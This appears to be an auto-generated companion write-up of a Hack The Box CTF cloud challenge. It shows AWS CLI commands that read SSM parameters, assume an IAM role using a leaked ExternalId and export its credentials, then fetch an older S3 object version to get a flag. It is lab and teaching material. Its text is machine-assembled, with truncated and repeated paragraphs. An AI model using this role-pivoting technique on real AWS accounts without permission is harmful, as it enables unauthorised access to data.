# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F0E8AD2ACF5F0DE1`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: cloud/False Ferry/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/cloud/False%20Ferry/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

False Ferry 22nd June 2026 Prepared By: kangwijen Challenge Author(s): kangwijen Difficulty: Very Easy

## Concept

False Ferry 22nd June 2026 Prepared By: kangwijen Challenge Author(s): kangwijen Difficulty: Very Easy

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- AWS CLI basics
- IAM and STS role assumption with ExternalId
- SSM parameter listing and JSON inspection

## Phases

### analysis: Finding the crossing parameters

Listing SSM parameters is one of the way to map out what a clerk identity can see, and the account context points directly at the /ferry/crossing/ namespace: Eight parameters come back: seven crossing IDs and one pointer named live-crossing-id. The suffixes on most of the crossing IDs give away their status without opening a single one: VOID, CLOSED, and DRAFT read as dead-record markers, ruling out five of the seven. CROSSING-7A3F is the only crossing ID left with no such suffix. Reading the po

```bash
aws ssm describe-parameters --output text

PARAMETERS      text    2026-07-14T13:59:38.212000+07:00   /ferry/crossing/live-crossing-id       String  1
PARAMETERS      text    2026-07-14T13:59:38.223000+07:00   /ferry/crossing/CROSSING-VOID-9B11     String  1
PARAMETERS      text    2026-07-14T13:59:38.235000+07:00   /ferry/crossing/CROSSING-CLOSED-5E22   String  1
PARAMETERS      text    2026-07-14T13:59:38.239000+07:00   /ferry/crossing/CROSSING-DRAFT-8D40    String  1
PARAMETERS      text    2026-07-14T13:59:38.227000+07:00   /ferry/crossing/CROSSING-VOID-3C21     String  1
PARAMETERS      text    2026-07-14T13:59:38.219000+07:00   /ferry/crossing/CROSSING-7A3F          String  1
PARAMETERS      text    2026-07-14T13:59:38.231000+07:00   /ferry/crossing/CROSSING-VOID-1A04     String  1
PARAMETERS      text    2026-07-14T13:59:38.242000+07:00   /ferry/crossing/CROSSING-VOID-2D77     String  1
```

### analysis: Finding the crossing parameters (command 2)

Listing SSM parameters is one of the way to map out what a clerk identity can see, and the account context points directly at the /ferry/crossing/ namespace: Eight parameters come back: seven crossing IDs and one pointer named live-crossing-id. The suffixes on most of the crossing IDs give away their status without opening a single one: VOID, CLOSED, and DRAFT read as dead-record markers, ruling out five of the seven. CROSSING-7A3F is the only crossing ID left with no such suffix. Reading the po

```bash
aws ssm get-parameter --name /ferry/crossing/live-crossing-id --output text

PARAMETER   arn:aws:ssm:us-east-1:584729103648:parameter/ferry/crossing/live-crossing-id  text    2026-07-14T13:59:38.212000+07:00   /ferry/crossing/live-crossing-id   String  CROSSING-7A3F   1
```

### analysis: Reading the live crossing record

The pointer only gave a name, not the content behind it, so pulling the full parameter is next: This one document hands over the rest of the chain: a role ARN to assume, an ExternalId that role's trust policy checks, an S3 bucket and key holding the manifest, and a specific version ID inside that key's history. The status: AUTHORIZED field also matches the pointer result, confirming this is the record that matters rather than one of the VOID or CLOSED entries. Testing whether the clerk identity

```bash
aws ssm get-parameter --name /ferry/crossing/CROSSING-7A3F --query 'Parameter.Value' --output text

{
  "crossing_id": "CROSSING-7A3F",
  "status": "AUTHORIZED",
  "issuer": "stormbound-coalition-ferry-office",
  "scanner_role_arn": "arn:aws:iam::584729103648:role/ferry-crossing-scanner",
  "scanner_external_id": "ferry-crossing-scanner-7a3f",
  "manifest_bucket": "ferry-crossing-manifest",
  "manifest_object_key": "manifests/morning-crossing-order.txt",
  "manifest_version_id": "08a2d8c7-e217-4694-ad13-2f379e87cfc2",
  "record_type": "crossing_manifest"
}
```

### analysis: Reading the live crossing record (command 2)

The pointer only gave a name, not the content behind it, so pulling the full parameter is next: This one document hands over the rest of the chain: a role ARN to assume, an ExternalId that role's trust policy checks, an S3 bucket and key holding the manifest, and a specific version ID inside that key's history. The status: AUTHORIZED field also matches the pointer result, confirming this is the record that matters rather than one of the VOID or CLOSED entries. Testing whether the clerk identity

```bash
aws s3api get-object --bucket ferry-crossing-manifest \
  --key manifests/morning-crossing-order.txt \
  --version-id 08a2d8c7-e217-4694-ad13-2f379e87cfc2 \
  /tmp/test.txt

An error occurred (AccessDenied) when calling the GetObject operation: User is not authorized to perform: s3:GetObjectVersion
```

### recon: Assuming the scanner role

The crossing document already supplied the role ARN and the ExternalId its trust policy expects, so assuming it is a direct plug-in of values already in hand: It succeeds because the ExternalId came from the live crossing document. Trying an ExternalId lifted from one of the VOID or CLOSED parameters would fail the trust policy check before the role is ever assumed. Export the scanner session credentials and confirm the new identity before doing anything else:

```bash
aws sts assume-role \
  --role-arn arn:aws:iam::584729103648:role/ferry-crossing-scanner \
  --role-session-name ferry-check \
  --external-id ferry-crossing-scanner-7a3f

{
    "Credentials": {
        "AccessKeyId": "",
        "SecretAccessKey": "",
        "SessionToken": "",
        "Expiration": "2026-07-14T08:02:55.424753+00:00"
    },
    "AssumedRoleUser": {
        "AssumedRoleId": "AROAQB1751E32W6IHT4X:ferry-check",
        "Arn": "arn:aws:sts::584729103648:assumed-role/ferry-crossing-scanner/ferry-check"
    },
    "PackedPolicySize": 0
}
```

### recon: Assuming the scanner role (command 2)

The crossing document already supplied the role ARN and the ExternalId its trust policy expects, so assuming it is a direct plug-in of values already in hand: It succeeds because the ExternalId came from the live crossing document. Trying an ExternalId lifted from one of the VOID or CLOSED parameters would fail the trust policy check before the role is ever assumed. Export the scanner session credentials and confirm the new identity before doing anything else:

```bash
export AWS_ACCESS_KEY_ID=
export AWS_SECRET_ACCESS_KEY=
export AWS_SESSION_TOKEN=

aws sts get-caller-identity

{
    "UserId": "AROAQB1751E32W6IHT4X:ferry-check",
    "Account": "584729103648",
    "Arn": "arn:aws:sts::584729103648:assumed-role/ferry-crossing-scanner/ferry-check"
}
```

### exploitation: Recovering the sealed manifest

Holding the scanner role now, listing every version of the manifest object is the next step, since the target is a specific version tied to CROSSING-7A3F, not whatever the key currently returns on a plain read: Three versions exist on this key, and the one marked IsLatest: true is not the version ID the crossing document named. Reading the current object shows why that distinction matters: The current object body authorizes CROSSING-VOID-9B11, one of the parameters already ruled out during enume

```bash
aws s3api list-object-versions \
  --bucket ferry-crossing-manifest \
  --prefix manifests/morning-crossing-order.txt

{
    "Versions": [
        {
            "VersionId": "a0b8db1d-4177-4473-a527-9600f94d778b",
            "IsLatest": true,
            "Size": 129,
            "LastModified": "2026-07-14T06:59:38+00:00"
        },
        {
            "VersionId": "ffbfbc78-e622-4054-b9a5-5ac89cab59e5",
            "IsLatest": false,
            "Size": 99,
            "LastModified": "2026-07-14T06:59:38+00:00"
        },
        {
            "VersionId": "08a2d8c7-e217-4694-ad13-2f379e87cfc2",
            "IsLatest": false,
            "Size": 124,
            "LastModified": "2026-07-14T06:59:38+00:00"
        }
    ],
    "Prefix": "manifests/morning-crossing-order.txt"
}
```

**Expected:** returns on a plain read: Three versions exist on this key, and the one marked IsLatest: true is not the version ID the crossing document named.

### exploitation: Recovering the sealed manifest (command 2)

Holding the scanner role now, listing every version of the manifest object is the next step, since the target is a specific version tied to CROSSING-7A3F, not whatever the key currently returns on a plain read: Three versions exist on this key, and the one marked IsLatest: true is not the version ID the crossing document named. Reading the current object shows why that distinction matters: The current object body authorizes CROSSING-VOID-9B11, one of the parameters already ruled out during enume

```bash
aws s3api get-object --bucket ferry-crossing-manifest \
  --key manifests/morning-crossing-order.txt \
  --version-id a0b8db1d-4177-4473-a527-9600f94d778b \
  /tmp/desk-manifest.txt
cat /tmp/desk-manifest.txt

CROSSING AUTHORIZATION
Batch: CROSSING-VOID-9B11
Status: RELEASED
Effective: 2026-06-15
Reference: emergency-release ED-2026-014
```

**Expected:** returns on a plain read: Three versions exist on this key, and the one marked IsLatest: true is not the version ID the crossing document named.

### exploitation: Recovering the sealed manifest (command 3)

Holding the scanner role now, listing every version of the manifest object is the next step, since the target is a specific version tied to CROSSING-7A3F, not whatever the key currently returns on a plain read: Three versions exist on this key, and the one marked IsLatest: true is not the version ID the crossing document named. Reading the current object shows why that distinction matters: The current object body authorizes CROSSING-VOID-9B11, one of the parameters already ruled out during enume

```bash
aws s3api get-object --bucket ferry-crossing-manifest \
  --key manifests/morning-crossing-order.txt \
  --version-id 08a2d8c7-e217-4694-ad13-2f379e87cfc2 \
  /tmp/sealed-manifest.txt
cat /tmp/sealed-manifest.txt

CROSSING RELEASE RECORD
Batch: CROSSING-7A3F
Authorized by: Stormbound Coalition Ferry Office
<REDACTED_FLAG>
```

**Expected:** returns on a plain read: Three versions exist on this key, and the one marked IsLatest: true is not the version ID the crossing document named.

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `cloud/False Ferry/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/cloud/False%20Ferry/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
